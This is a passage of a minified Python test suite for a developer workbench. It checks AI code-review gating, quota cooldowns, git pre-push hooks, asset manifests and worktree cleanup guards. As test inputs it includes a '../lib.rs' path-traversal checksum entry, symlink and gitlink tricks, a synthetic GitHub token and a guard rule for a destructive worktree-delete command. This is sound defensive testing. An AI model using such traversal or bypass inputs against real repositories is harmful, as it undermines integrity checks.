v1\n';_K4='issues';_K5='02_CANDIDATE.png';_K6='01_REFERENCE.png';_K7='skills/factorio-2-1-api';_K8='merge';_K9='gh pr create --title ok';_M0='HEAD~1..HEAD';_M1='+1 ahead of origin/main';_M2='s.jsonl';_M3='pub fn a() {}\n';_M4='keep.txt';_M5='evil.txt';_M6='cube.glb';_M7='added_concurrently.txt';_M8='DO_NOT_DELETE\n';_M9='    sys.exit(1)';_N0='skyfoundry-ash-lab-v3';_N1='r33_glb_manifest.json';_N2='merge_only_secret.txt';_N3='asset.bin';_N4='Plans';_N5='HEAD~1';_N6='--systemd';_N7='--porcelain';_N8='helper-hint.sh';_N9='custom_builder';_P0='.gemini/config';_P1='#!/bin/sh\necho v1\n';_P2='#!/bin/sh\necho ok\n';_P3='shell';_P4='sessions-index.json';_P5='rollback_incomplete';_P6='pre-commit';_P7='develop';_P8='codex:chatgpt';_P9='02_second.txt';_Q0='.gemini';_Q1='--code-dir';_Q2='--allow-empty';_Q3='#!/bin/sh\nexit 1\n';_Q4='skills';_Q5='sha256';_Q6='reason';_Q7='mesh.bin';_Q8='locked\n';_Q9='create';_R0='code_dir';_R1='--tags';_R2='repo-installs.json';_R3='factorio-workbench';_R4='WB_CI_RELAXED_PERF';_R5='update-index';_R6='issues_major';_R7='wb-verify';_R8='vault_dir';_R9='systemctl';_T0='Projects/Chron.md';_T1='--preview';_T2='--git-dir';_T3='skill_files';_T4='run_command';_T5='replace';_T6='malformed sha256';_T7='feat-r1-bad';_T8='config.lock';_T9='UNSCANNED\n';_U0='--workspace'
def _g(git_bin,repo_p,env_d,*gargs):return subprocess.run([git_bin,"-C",str(repo_p),*gargs],env=env_d,check=True)
def _gac(repo_p,env_d,msg,*paths):_g(REAL_GIT,repo_p,env_d,"add",*(paths or(".",)));_g(REAL_GIT,repo_p,env_d,_S49,"-q","-m",msg)
def _valid_png(pad=0):
 import struct as _s,zlib as _z
 def _c(t,d):return _s.pack(">I",len(d))+t+d+_s.pack(">I",_z.crc32(t+d)&0xffffffff)
 p=_c(b"tEXt",b"Comment\x00"+b"p"*pad)if pad>0 else b"";return b"\x89PNG\r\n\x1a\n"+_c(b"IHDR",_s.pack(_G9,1,1,8,2,0,0,0))+p+_c(b"IDAT",_z.compress(b"\x00\x13\x4b\xa7"))+_c(b"IEND",b"")
def _stub_cdx_ok(h):
 _stub(h/'.local'/'bin'/_A0,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n")
def _run_ok(cmd,env_d,**kw):return subprocess.run(cmd,env=env_d,check=True,**kw)
def _run_t(cmd,env_d,**kw):return subprocess.run(cmd,env=env_d,capture_output=True,text=True,**kw)
def _inst_ok(env_d):return subprocess.run([str(REPO/_S5)],env=env_d,check=True,capture_output=True)
def _init_bare(b_p,env_d):return subprocess.run([REAL_GIT,"init",_G5,"-q","-b","main",str(b_p)],env=env_d,check=True)
def _setup_repo_cfg(r_p,b_p,env_d):_g(REAL_GIT,r_p,env_d,_S31,_S50,"t@example.com");_g(REAL_GIT,r_p,env_d,_S31,_S52,"T");_g(REAL_GIT,r_p,env_d,_B1,"add",_S34,str(b_p))
def _rc0(cmd,env_d,**kw):kw.setdefault("capture_output",True);return subprocess.run(cmd,env=env_d,**kw).returncode==0
def _lbin(h,name):return str(h/".local"/"bin"/name)
def _push_seed(r_p,env_d,br="main"):_run_ok([REAL_GIT,"-C",str(r_p),"push","-q","-u",_S34,br],dict(env_d,REVIEW_SKIP="seed"))
def _run_c(c,e,**k):return subprocess.run(c,env=e,capture_output=True,**k)
def test_w1_visual_cross_review_markers_cooldowns_and_agents_budget(tmp_path:Path):
 tp=tmp_path;import time;s=REPO/_E0;c=s.read_text();p=c.splitlines();q=len(c.encode("utf-8"));assert len(p)<=65;assert q<=4096;assert "Codex" in c and "Carbon" in c;assert "--kind visual" in c;i=_env(tp);_inst_ok(i);cr=_lbin(tp,_S6);T=_lbin(tp,_S27);import struct;import zlib
 def _png_chunk(tag:bytes,data:bytes)->bytes:return struct.pack(">I",len(data))+tag+data+struct.pack(">I",zlib.crc32(tag+data)&0xFFFFFFFF)
 k=(b"\x89PNG\r\n\x1a\n"+_png_chunk(b"IHDR",struct.pack(_G9,1,1,8,2,0,0,0))+_png_chunk(b"IDAT",zlib.compress(b"\x00\x13\x4b\xa7"))+_png_chunk(b"IEND",b""));u=tp/"northstar_ash.png";e=tp/"bevy_bay_slice.png";u.write_bytes(k);e.write_bytes(k);v=tp/"not_an_image.png";v.write_text("plain text disguised as png");w=tp/"sym_cand.png";w.symlink_to(e);l=tp/"codex-invocations.jsonl";f=tp/"agy-invocations.jsonl";x=NL.join([_S23,_G6,"args = sys.argv[1:]","prompt = sys.stdin.read()","cwd_files = sorted(os.listdir('.'))","is_reg = {f: (os.path.isfile(f) and not os.path.islink(f)) for f in cwd_files}","log = os.environ.get('W1_CODEX_LOG')","if log:","    with open(log, 'a', encoding='utf-8') as f:","        f.write(json.dumps({'args': args, 'cwd_files': cwd_files, 'is_reg': is_reg, 'prompt': prompt}) + '\\n')","mode = os.environ.get('W1_CODEX_MODE', 'ok')","if mode == 'ok':","    print('Verdict: OK\\nVisual & code parity verified.')",_E6,"if mode == 'issues_major':","    print('Verdict: ISSUES\\n### Major\\n- Fix roughness at shader.wgsl:12')",_E6,"if mode == 'issues_blocker':","    print('Verdict: ISSUES\\n### Blocker\\n- Unbound uniform at shader.wgsl:44')",_E6,"if mode == 'quota_clock':","    sys.stderr.write('ERROR: You hit your usage limit. Try again at 8:46 PM.\\n')",_M9,"sys.exit(1)","",]);D=NL.join([_S23,_G6,"args = sys.argv[1:]","evt = json.loads(sys.stdin.readline())","model = args[args.index('--model') + 1] if '--model' in args else ''","log = os.environ.get('W1_AGY_LOG')","if log:","    with open(log, 'a', encoding='utf-8') as f:","        f.write(json.dumps({'args': args, 'model': model}) + '\\n')","is_opus = 'claude' in model or 'opus' in model","mode = os.environ.get('W1_OPUS_MODE' if is_opus else 'W1_GEMINI_MODE', 'ok')","if mode == 'ok':","    resp, st, err = 'Verdict: OK\\nClean.', 'SUCCESS', ''","elif mode == 'quota_95h':","    resp, st, err = '', 'ERROR', 'Third-party quota reached. Please switch to Gemini models or upgrade your subscription to increase your limits. Resets in 95h14m12s.'","    print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': st, 'response': resp, 'error': err}}))","    sys.exit(3)","else:","    resp, st, err = 'Verdict: ISSUES\\n### Blocker\\n- Broken invariant', 'SUCCESS', ''","print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': st, 'response': resp, 'error': err}}))","",]);_stub(tp/_S22/_A0,x);_stub(tp/_S22/"agy",D);a=dict(i,W1_CODEX_LOG=str(l),W1_AGY_LOG=str(f));E=_run_t([cr,_S32,_C1,_S33,"check look"],a);assert E.returncode==2;r=_run_t([cr,_S32,"plan",_S33,"g",_D2,str(e)],a);assert r.returncode==2;F=_run_t([cr,_S32,_C1,_S33,"g",_D2,str(w)],a);assert F.returncode==2 and "symlink" in F.stderr.lower();t=_run_t([cr,_S32,_C1,_S33,"g",_D2,str(v)],a);assert t.returncode==2
 for G in("opus",_E4,"claude","gemini"):N=_run_t([cr,_S32,_C1,_S33,"g",_D2,str(e),_S9,G],a);assert N.returncode==2
 y=_run_t([cr,_S32,_C1,_S33,"g",_D2,str(e)],dict(a,CODEX_THREAD_ID="t1"));assert y.returncode==2;M=_run_t([cr,_S32,_C1,_S33,"Verify Ash Break parity","--ref",str(u),_D2,str(e)],a);assert M.returncode==0;assert not f.exists();m=[json.loads(ln)for ln in l.read_text().splitlines()if ln.strip()];assert len(m)==1;vc=m[0];assert _K6 in vc["cwd_files"];assert _K5 in vc["cwd_files"];assert vc["is_reg"][_K6]is True;assert vc["is_reg"][_K5]is True;A=vc["args"];z=[O for O,U in enumerate(A)if U=="-i"];assert[A[O+1]for O in z]==[_K6,_K5,]
 for n in("REFERENCE","CANDIDATE","value distribution","silhouette","HUD"):assert n.lower()in vc[_A9].lower()
 primary=tp/"code"/"skygame";primary.mkdir(parents=True);_g("git",str(primary),i,"init","-q","-b","main");_g("git",str(primary),i,_S31,_S50,_B3);_g("git",str(primary),i,_S31,_S52,"T");(primary/_H3).write_text(_F1);_g("git",str(primary),i,"add",".");_g("git",str(primary),i,_S49,"-q","-m","init");b=tp/"orca-wt"/"feat-a";b.parent.mkdir(parents=True);_g("git",str(primary),i,_S58,"add","-q","-b","feat/a",str(b),"main");(b/_H3).write_text("fn main() { println!(\"ok\"); }\n");_g("git",str(b),i,"add",_H3);_g("git",str(b),i,_S49,"-q","-m","feat a");tree_oid=_run_ok(["git","-C",str(b),_S41,_J2],i,capture_output=True,text=True).stdout.strip();sys.path.insert(0,str(REPO/"lib"));import importlib;import wbconf as repo_wbconf;importlib.reload(repo_wbconf)
 def _check_auth()->bool:
  a=os.environ.get(_S0);os.environ[_S0]=str(tp/_S10)
  try:return repo_wbconf.has_authorizing_code_review(str(primary),tree_oid,ttl_minutes=45.0)
  finally:
   if a is None:os.environ.pop(_S0,None)
   else:os.environ[_S0]=a
 _run_ok([cr,_S32,_C1,_S33,"v",_D2,str(e),_S30,str(b)],a,capture_output=True);assert not _check_auth();_run_ok([cr,_S32,"plan",_S33,"p",_S30,str(b),_S35,_C3],a,capture_output=True);assert not _check_auth();_run_ok([cr,_S32,"code",_S33,"partial",_S30,str(b),_S92,str(b/_H3)],a,capture_output=True);assert not _check_auth();(b/_H3).write_text("fn main() { /* dirty */ }\n");_run_ok([cr,_S32,"code",_S33,"dirty wt",_S30,str(b),_S35,_C3],a,capture_output=True);_g("git",str(b),i,_S21,"--",_H3);assert not _check_auth();_run_ok([cr,_S32,"code",_S33,"r1 issues",_S30,str(b),_S35,_C3],dict(a,W1_CODEX_MODE=_R6),capture_output=True);assert not _check_auth();d=tp/"r1-notes.md";d.write_text("codex:F1: Rejected minor item with evidence.\n");_run_ok([cr,_S32,"code",_S33,"r2 blocker",_S30,str(b),_S35,_C3,_S73,"2",_S84,str(d)],dict(a,W1_CODEX_MODE="issues_blocker"),capture_output=True);assert not _check_auth();_run_ok([cr,_S32,"code",_S33,"r2 without fresh r1",_S30,str(b),_S35,_C3,_S73,"2",_S84,str(d)],dict(a,W1_CODEX_MODE=_R6,W1_OPUS_MODE="ok"),capture_output=True);assert not _check_auth();_run_ok([cr,_S32,"code",_S33,"r1 fresh",_S30,str(b),_S35,_C3],dict(a,W1_CODEX_MODE=_R6),capture_output=True);_run_ok([cr,_S32,"code",_S33,"same fam",_S30,str(b),_S35,_C3,"--author-family","gemini",_S9,_E4],a,capture_output=True);assert not _check_auth();_run_ok([cr,_S32,"code",_S33,"r1 fresh",_S30,str(b),_S35,_C3,_S73,"2",_S84,str(d)],dict(a,W1_CODEX_MODE=_R6,W1_OPUS_MODE="ok"),capture_output=True);_g("git",str(primary),i,_K8,_H1,"-q","feat/a");assert _check_auth()is True
 if f.exists():f.unlink()
 P=_run_t([cr,_S32,"doc",_S33,"trigger opus 95h cap",_S92,str(d)],dict(a,W1_CODEX_MODE="ok",W1_OPUS_MODE="quota_95h"));assert P.returncode==0;j=tp/_S10;h=j/"quota-cooldowns.json";H=j/"quota-cooldowns.json.lock";assert h.is_file()and H.is_file();B=json.loads(h.read_text());I=B.get("pools",B);assert _D1 in I;J=float(I[_D1]["expires_at"]);assert(95*3600)<(J-time.time())<=(96*3600);f.unlink();Q=_run_t([cr,_S32,"doc",_S33,"cached skip opus",_S92,str(d)],dict(a,W1_CODEX_MODE="ok",W1_OPUS_MODE="quota_95h"));assert Q.returncode==0;assert not f.exists();R=_run_t([cr,_S32,"doc",_S33,"codex author uses agy gemini",_S92,str(d)],dict(a,CODEX_THREAD_ID="t-cdx",W1_GEMINI_MODE="ok",W1_OPUS_MODE="quota_95h"));assert R.returncode==0;o=[json.loads(ln)for ln in f.read_text().splitlines()if ln.strip()];assert len(o)==1 and "gemini" in o[0]["model"];S=_run_t([cr,_S32,"doc",_S33,"codex clock cap",_S92,str(d),_S9,_A0],dict(a,W1_CODEX_MODE="quota_clock"));assert S.returncode==4;C=json.loads(h.read_text()).get("pools",{});assert _P8 in C;assert 60<(float(C[_P8]["expires_at"])-time.time())<=905;K=_run_t([T],a);assert K.returncode==0;assert _D1 in K.stdout and _P8 in K.stdout;L=_run_t([cr,"--probe-quota",_S32,"doc",_S33,"clear pools",_S92,str(d)],dict(a,W1_CODEX_MODE="ok",W1_OPUS_MODE="ok"));assert L.returncode==0;g=json.loads(h.read_text()).get("pools",{});assert _D1 not in g and _P8 not in g
def test_w2_pre_push_hook_chaining_review_gate_and_committed_tree_manifests(tmp_path:Path):
 tp=tmp_path;import hashlib;env=_env(tp);_inst_ok(env);cr=_lbin(tp,_S6);i=_lbin(tp,_S7);l=_lbin(tp,_R7);assert Path(i).is_file();assert Path(l).is_file();_stub(tp/_S22/_A0,"#!/bin/sh\ncat >/dev/null\necho 'Verdict: OK\nClean.'\n",);_stub(tp/_S22/"agy",AGY_STUB)
 def _init_repo_pair(name:str,custom_hooks_dir:Path|None=None):
  b=tp/f"{name}-origin.git";a=tp/"code"/name;a.mkdir(parents=True);_run_ok(["git","init","-q",_G5,"-b","main",str(b)],env);_g("git",str(a),env,"init","-q","-b","main");_g("git",str(a),env,_S31,_S50,_B3);_g("git",str(a),env,_S31,_S52,"T");_g("git",str(a),env,_B1,"add",_S34,str(b))
  if custom_hooks_dir is not None:custom_hooks_dir.mkdir(parents=True,exist_ok=True);_g("git",str(a),env,_S31,_S2,str(custom_hooks_dir))
  (a/_S67).write_text("pub fn v() -> u32 { 1 }\n");_g("git",str(a),env,"add",".");_g("git",str(a),env,_S49,"-q","-m","seed");_g("git",str(a),dict(env,REVIEW_SKIP="seed"),"push","-q","-u",_S34,"main");return a,b
 j=tp/"custom-git-hooks";repo,C=_init_repo_pair("litho",custom_hooks_dir=j);b=tp/"chained-hook.json";_stub(j/_S3,NL.join([_S23,_G6,"stdin_data = sys.stdin.read()","log = os.environ.get('CHAIN_LOG')","if log:","    open(log, 'w', encoding='utf-8').write(json.dumps({'argv': sys.argv[1:], 'stdin': stdin_data}))","sys.exit(int(os.environ.get('CHAIN_EXIT', '0')))","",]),)
 for _ in range(2):ri=_run_t([i,_S38,_S30,str(repo)],env);assert ri.returncode==0
 wt=tp/"orca-wt"/"r33-ramp";wt.parent.mkdir(parents=True,exist_ok=True);_g("git",str(repo),env,_S58,"add","-q","-b","topic/ramp",str(wt),"main");(wt/_S67).write_text("pub fn v() -> u32 { 2 }\n");_g("git",str(wt),env,"add",_S67);_g("git",str(wt),env,_S49,"-q","-m","bump v");m=_run_t(["git","-C",str(wt),"push",_S34,"topic/ramp:main"],dict(env,CHAIN_LOG=str(b)));assert m.returncode!=0;assert _S6 in(m.stderr+m.stdout);w=_run_t(["git","-C",str(wt),"push",_S34,"topic/ramp:refs/heads/topic/ramp"],dict(env,CHAIN_LOG=str(b)));assert w.returncode==0;g=json.loads(b.read_text());assert g["argv"][0]==_S34;assert "refs/heads/topic/ramp" in g["stdin"];o=_run_t(["git","-C",str(wt),"push",_S34,":refs/heads/topic/ramp"],dict(env,CHAIN_LOG=str(b),CHAIN_EXIT="7"));assert o.returncode!=0;B=_run_t([cr,_S32,"code",_S33,"bump v",_S30,str(wt),_S35,_C3],env);assert B.returncode==0;_g("git",str(repo),env,_K8,_H1,"-q","topic/ramp");b.unlink(missing_ok=True);y=_run_t(["git","-C",str(repo),"push",_S34,"topic/ramp:refs/heads/topic/ramp-v2","main:refs/heads/main"],dict(env,CHAIN_LOG=str(b)));assert y.returncode==0;n=json.loads(b.read_text());assert len([ln for ln in n["stdin"].splitlines()if ln.strip()])==2;e=tp/_A1;u=tp/"vault-origin.git";_run_ok(["git","init","-q",_G5,"-b","main",str(u)],env);_g("git",str(e),env,"init","-q","-b","main");_g("git",str(e),env,_S31,_S50,_B3);_g("git",str(e),env,_S31,_S52,"T");_g("git",str(e),env,_B1,"add",_S34,str(u));(e/"Notes.md").write_text("# Clean vault note\n");_g("git",str(e),env,"add","-A");_g("git",str(e),env,_S49,"-q","-m","vault note");pv=_run_t(["git","-C",str(e),"push",_S34,"main"],env);assert pv.returncode==0;(e/_S82).write_text("a"*64+"  missing_in_vault.bin\n");_g("git",str(e),env,"add",_S82);_g("git",str(e),env,_S49,"-q","-m","broken vault manifest");assert _run_t(["git","-C",str(e),"push",_S34,"main"],env).returncode!=0;a,A=_init_repo_pair("assets-game");(a/_S95).write_text("/assets/glb/*.glb\n");(a/_A5/"glb").mkdir(parents=True);f=b"glTF\x02\x00\x00\x00\x0c\x00\x00\x00";h=hashlib.sha256(f).hexdigest();d=a/_A5/"glb"/"r29_step_ramp_belt.glb";d.write_bytes(f);(a/_A5/_S82).write_text(f"{h}  glb/r29_step_ramp_belt.glb\n");_g("git",str(a),env,"add",_S95,_K2);_g("git",str(a),env,_S49,"-q","-m","add sums without glb");r=_run_t(["git","-C",str(a),"push",_S34,"main"],dict(env,REVIEW_SKIP="hotfix"));assert r.returncode!=0;assert "r29_step_ramp_belt.glb" in(r.stderr+r.stdout);_g("git",str(a),env,"add","-f",_S78);t=_run_t(["git","-C",str(a),"push",_S34,"main"],dict(env,REVIEW_SKIP="hotfix"));assert t.returncode!=0;_g("git",str(a),env,_B8,"-q","HEAD",_S78);p=tp/"external.glb";p.write_bytes(f);d.unlink();d.symlink_to(p);_g("git",str(a),env,"add","-f",_S78);_g("git",str(a),env,_S49,"-q","-m","commit symlink glb");s=_run_t(["git","-C",str(a),"push",_S34,"main"],dict(env,REVIEW_SKIP="hotfix"));assert s.returncode!=0 and "symlink" in(s.stderr+s.stdout).lower();c=tp/"sub-glb";c.mkdir();_g("git",str(c),env,"init","-q","-b","main");_g("git",str(c),env,_S31,_S50,_B3);_g("git",str(c),env,_S31,_S52,"T");(c/"x").write_text("x");_g("git",str(c),env,"add","x");_g("git",str(c),env,_S49,"-q","-m","sub");v=subprocess.run(["git","-C",str(c),_S41,"HEAD"],capture_output=True,text=True,check=True).stdout.strip();d.unlink();d.write_bytes(f);_g("git",str(a),env,"rm","-q","--cached",_S78);_g("git",str(a),env,"add","-f",_S78);_g("git",str(a),env,_R5,"--add","--cacheinfo",f"160000,{v},assets/glb/gitlink_mod.glb");(a/_A5/_N1).write_text(json.dumps({_A5:[{"path":"glb/gitlink_mod.glb"}]}));_g("git",str(a),env,"add",_H5);_g("git",str(a),env,_S49,"-q","-m","add gitlink manifest");k=_run_t(["git","-C",str(a),"push",_S34,"main"],dict(env,REVIEW_SKIP="hotfix"));assert k.returncode!=0 and "gitlink" in(k.stderr+k.stdout).lower();_g("git",str(a),env,_R5,"--force-remove","assets/glb/gitlink_mod.glb");(a/_A5/_S82).write_text(f"{h}  ../lib.rs\n");(a/_A5/_N1).write_text(json.dumps({"files":["glb/r29_step_ramp_belt.glb"]}));_g("git",str(a),env,"add",_K2,_H5);_g("git",str(a),env,_S49,"-q","-m","traversal sums");x=_run_t(["git","-C",str(a),"push",_S34,"main"],dict(env,REVIEW_SKIP="hotfix"));assert x.returncode!=0;q=a/_A5/"glb"/"step ramp belt v2.glb";q.write_bytes(f);(a/_A5/_S82).write_text(f"{h}  glb/r29_step_ramp_belt.glb\n{h} *glb/step ramp belt v2.glb\n",);(a/_A5/_N1).write_text(json.dumps({_A5:[{"path":"glb/r29_step_ramp_belt.glb"},{"path":"glb/step ramp belt v2.glb"}]}),);_g("git",str(a),env,"add","-f","assets/glb/step ramp belt v2.glb",_K2,_H5);_g("git",str(a),env,_S49,"-q","-m","commit regular glbs");rv=_run_t([l,_S30,str(a)],env);assert rv.returncode==0;z=_run_t(["git","-C",str(a),"push",_S34,"HEAD:main"],dict(env,REVIEW_SKIP="verified asset commit"));assert z.returncode==0
def test_w3_wb_run_cargo_clippy_and_verified_bevy_adapters(tmp_path:Path):
 c=tmp_path;import time;a=_env(c);i=c/"wb-logs";a["WB_LOG_DIR"]=str(i);_inst_ok(a);b=_lbin(c,_S66);m=str(c/_S4/_N8);assert Path(b).is_file();u=NL.join([_S23,_S81,"sub = sys.argv[1] if len(sys.argv) > 1 else ''","mode = os.environ.get('W3_CARGO_MODE', 'fail_one')","for i in range(120):","    print(f'   Compiling crate_{i} v0.1.0')","if sub == 'clippy':","    print('warning: needless borrow\\n  --> crates/sim/src/lib.rs:42:9\\n   |\\n42 |     foo(&x);\\n   |         ^^')",_E6,"for i in range(80):","    print(f'test sim::case_{i} ... ok')","if mode == 'green':","    print('\\ntest result: ok. 80 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.12s\\n')",_E6,"print('test sim::panics ... FAILED')","print('\\nfailures:\\n\\n---- sim::panics stdout ----')","print(\"thread 'sim::panics' panicked at crates/sim/src/lib.rs:99:5:\\nassertion `left == right` failed: 7 != 8\")","print('\\nfailures:\\n    sim::panics\\n')","print('test result: FAILED. 80 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.15s')","sys.exit(101)","",]);_stub(c/_S22/"cargo",u);f=_run_t([b,"cargo-test",_U0],a);assert f.returncode==101;assert "Compiling crate_10" not in f.stdout;assert "test sim::case_10 ... ok" not in f.stdout;assert "assertion `left == right` failed: 7 != 8" in f.stdout;assert "test result: FAILED. 80 passed; 1 failed" in f.stdout;n=list(i.glob("*.log"));assert len(n)>=1 and "Compiling crate_50" in n[0].read_text();j=_run_t([b,"cargo-test",_U0],dict(a,W3_CARGO_MODE="green"));assert j.returncode==0;assert "Compiling crate_" not in j.stdout;assert "80 passed" in j.stdout;g=_run_t([b,"clippy",_U0],a);assert g.returncode==0;assert "needless borrow" in g.stdout and "crates/sim/src/lib.rs:42:9" in g.stdout;assert "Compiling crate_" not in g.stdout;o=c/"sleeper.py";A=c/"grandchild.pid";_stub(o,NL.join([_S23,"import subprocess, sys, time","p = subprocess.Popen(['python3', '-c', 'import time; time.sleep(30)'])",f"open({str(A)!r}, 'w').write(str(p.pid))","sys.stdout.flush()","time.sleep(30)","",]),);v=_run_t([b,_S59,"--timeout","1","--",str(o)],a);assert v.returncode==124;time.sleep(0.2);B=int(A.read_text().strip())
 try:
  os.kill(B,0);p=Path(f"/proc/{B}/stat")
  if not(p.exists()and ") Z " in p.read_text(encoding="utf-8",errors=_T5)):raise AssertionError(f"grandchild {B} leaked after wb-run timeout")
 except ProcessLookupError:pass
 d=c/"fake-bevy";r=c/"bevy-env.json";_stub(d,NL.join([_S23,_G6,"ALLOW = ('LP_NUM_THREADS', 'RUST_LOG', 'VK_ICD_FILENAMES', 'VK_DRIVER_FILES', 'LIBGL_ALWAYS_SOFTWARE', 'MESA_LOADER_DRIVER_OVERRIDE', 'WGPU_ADAPTER_NAME', 'WGPU_BACKEND', 'WGPU_POWER_PREFERENCE')","doc = {k: os.environ[k] for k in ALLOW if k in os.environ}","doc['has_synthetic_ci_secret'] = ('SYNTHETIC_CI_SECRET' in os.environ)",f"open({str(r)!r}, 'w').write(json.dumps(doc))","mode = os.environ.get('W3_BEVY_ADAPTER', 'lavapipe')","if mode == 'lavapipe':","    print('\\x1b[32m INFO\\x1b[0m bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19.1.1, 256 bits)\", vendor: 65541, device: 0, device_type: Cpu, driver: \"llvmpipe\", driver_info: \"Mesa 24.2\", backend: Vulkan }')","    print('SMOKE_READY 60/60 pipelines')","elif mode == 'hw_nvidia':","    print('\\x1b[32m INFO\\x1b[0m bevy_render::renderer: AdapterInfo { name: \"NVIDIA RTX 2000 Ada Generation Laptop GPU\", vendor: 4318, device: 10424, device_type: DiscreteGpu, driver: \"NVIDIA\", driver_info: \"595.112.07\", backend: Vulkan }')","    print('FRAME_P95_MS=3.42')","elif mode == 'multi_enum_fallback':","    print('DEBUG wgpu_hal::vulkan: Enumerated candidate AdapterInfo { name: \"NVIDIA RTX 2000 Ada\", vendor: 4318, device: 10424, device_type: DiscreteGpu, driver: \"NVIDIA\", driver_info: \"595\", backend: Vulkan }')","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19.1.1, 256 bits)\", vendor: 65541, device: 0, device_type: Cpu, driver: \"llvmpipe\", driver_info: \"Mesa\", backend: Vulkan }')","elif mode == 'silent':","    print('App exited without logging any adapter')",_F9,"",]),);e=dict(a,VK_ICD_FILENAMES="/poison/icd.json",VK_DRIVER_FILES="/poison/driver.json",LIBGL_ALWAYS_SOFTWARE="1",MESA_LOADER_DRIVER_OVERRIDE="zink",LP_NUM_THREADS="2",SYNTHETIC_CI_SECRET="ghp_synthetic_never_serialize_to_tmp_99",);w=_run_t([b,"cargo-test",_U0],dict(e,W3_CARGO_MODE="green"));assert w.returncode==0;q=_run_t([b,_S59,"--",str(d)],dict(e,W3_BEVY_ADAPTER="lavapipe"));assert q.returncode==0;assert "[CPU-LAVAPIPE: VERIFIED - functional/CI only, invalid for GPU ms budgets]" in q.stdout;x=r.read_text();h=json.loads(x);assert h["has_synthetic_ci_secret"]is True;y=str(len(os.sched_getaffinity(0))if hasattr(os,"sched_getaffinity")else(os.cpu_count()or 1));assert h["LP_NUM_THREADS"]==y;assert "MESA_LOADER_DRIVER_OVERRIDE" not in h;assert "/poison/icd.json" not in h.get("VK_ICD_FILENAMES","");z=_run_t([b,_S59,"--",str(d)],dict(e,W3_BEVY_ADAPTER="hw_nvidia"));assert z.returncode==2;s=_run_t([b,_S51,"--",str(d)],dict(e,W3_BEVY_ADAPTER="hw_nvidia"));assert s.returncode==0;assert "[HW-VULKAN: VERIFIED NVIDIA RTX 2000 Ada Generation Laptop GPU]" in s.stdout;_l=json.loads(r.read_text())
 for _p in("VK_ICD_FILENAMES","VK_DRIVER_FILES","LIBGL_ALWAYS_SOFTWARE","MESA_LOADER_DRIVER_OVERRIDE"):assert _p not in _l
 for _y in list(i.glob("*.log")):t=_y.read_text();assert "SYNTHETIC_CI_SECRET" not in t and "ghp_synthetic_never_serialize" not in t
 k=_run_t([b,_S51,"--",str(d)],dict(e,W3_BEVY_ADAPTER="multi_enum_fallback"));assert k.returncode==2;assert "[UNVERIFIED-ADAPTER]" in(k.stdout+k.stderr);l=_run_t([b,_S51,"--",str(d)],dict(e,W3_BEVY_ADAPTER="silent"));assert l.returncode==2;assert "[UNVERIFIED-ADAPTER]" in(l.stdout+l.stderr);_z=_run_t([m],a,input=json.dumps({_S13:"w3-h1",_S19:"Bash",_S15:{_S36:"cargo test --workspace"}}));assert _S66 in json.loads(_z.stdout)[_S87][_C6];_q=_run_t([m],a,input=json.dumps({_S13:"w3-h2",_S19:"Bash",_S15:{_S36:"wb-run cargo-test --workspace"}}));assert _q.stdout==""
def test_w4_orca_path_guard_wb_rm_worktree_and_wb_archive_lab(tmp_path):
 c=tmp_path;import hashlib;A=_env(c);_inst_ok(A);g=_lbin(c,_S80);f=_lbin(c,_S14);l=_lbin(c,'wt');y=_lbin(c,_S27);z=str(c/_S4/_N8);assert Path(g).is_file();assert Path(f).is_file();B=c/'early-bin';C=c/'late-bin';B.mkdir();C.mkdir();_stub(B/'orca',"#!/bin/sh\necho 'GNOME Orca screen reader 46.0'\n");_stub(C/'orca-ide','#!/bin/sh\nif [ "$1" = --help ]; then echo \'orca worktree agent-context\'; elif [ "$1" = --version ]; then echo \'1.4.312\'; else echo \'{"ok":true,"result":{"worktrees":[]}}\'; fi\n');m=dict(A,PATH=f"{B}:{C}:{A['PATH']}");n=_run_t([str(REPO/_S5),_A4],m);assert '[WARN] orca' in n.stdout and 'screen reader' in n.stdout.lower();o=_run_t([y],m);assert 'screen reader' in o.stdout.lower()or 'orca:WARN' in o.stdout;ar=_run_t([z],A,input=json.dumps({_S13:'w4-h1',_S19:'Bash',_S15:{_S36:'orca worktree rm --worktree id:abc --delete-branch'}}));assert _S80 in json.loads(ar.stdout)[_S87][_C6];d=c/'code'/'skyfoundry';d.mkdir(parents=True);_g('git',str(d),A,'init','-q','-b','main');_g('git',str(d),A,_S31,_S50,_B3);_g('git',str(d),A,_S31,_S52,'T');(d/_S95).write_text('/dist/\n/release/\n');(d/'main.rs').write_text(_F1);_g('git',str(d),A,'add','.');_g('git',str(d),A,_S49,'-q','-m','init');am=_run_ok([l,_Q9,str(d),_J6],A,capture_output=True,text=True);e=Path(am.stdout.strip());assert e.is_dir();h=b'LINUX64_RELEASE_TAR_GZ_PAYLOAD_V1';ab=hashlib.sha256(h).hexdigest();(e/'dist').mkdir();(e/'dist'/_S61).write_bytes(h);j=_run_t([g,_J6,_H2],A);assert j.returncode!=0;assert _S61 in j.stderr+j.stdout;assert e.is_dir();_t=e/'backup';at=_run_t([g,_J6,_S96,str(_t)],A);assert at.returncode!=0 and e.is_dir();p=c/'sym-into-wt';p.symlink_to(e);_y=_run_t([g,_J6,_S96,str(p/'saved')],A);assert _y.returncode!=0 and e.is_dir();i=c/'preserve-conflict';(i/'dist').mkdir(parents=True);(i/'dist'/_S61).write_bytes(b'OLDER_DIFFERENT_BUILD');af=_run_t([g,_J6,_S96,str(i)],A);assert af.returncode!=0 and e.is_dir();assert(i/'dist'/_S61).read_bytes()==b'OLDER_DIFFERENT_BUILD';(d/'dist').mkdir();(d/'dist'/_S61).write_bytes(b'STALE_PRIMARY_DIST');ag=_run_t([g,_J6],A);assert ag.returncode!=0 and e.is_dir();q=c/'preserved-artifacts';ah=_run_t([g,_J6,_S96,str(q),_H2],A);assert ah.returncode==0;assert not e.exists();r=q/'dist'/_S61;assert r.is_file()and 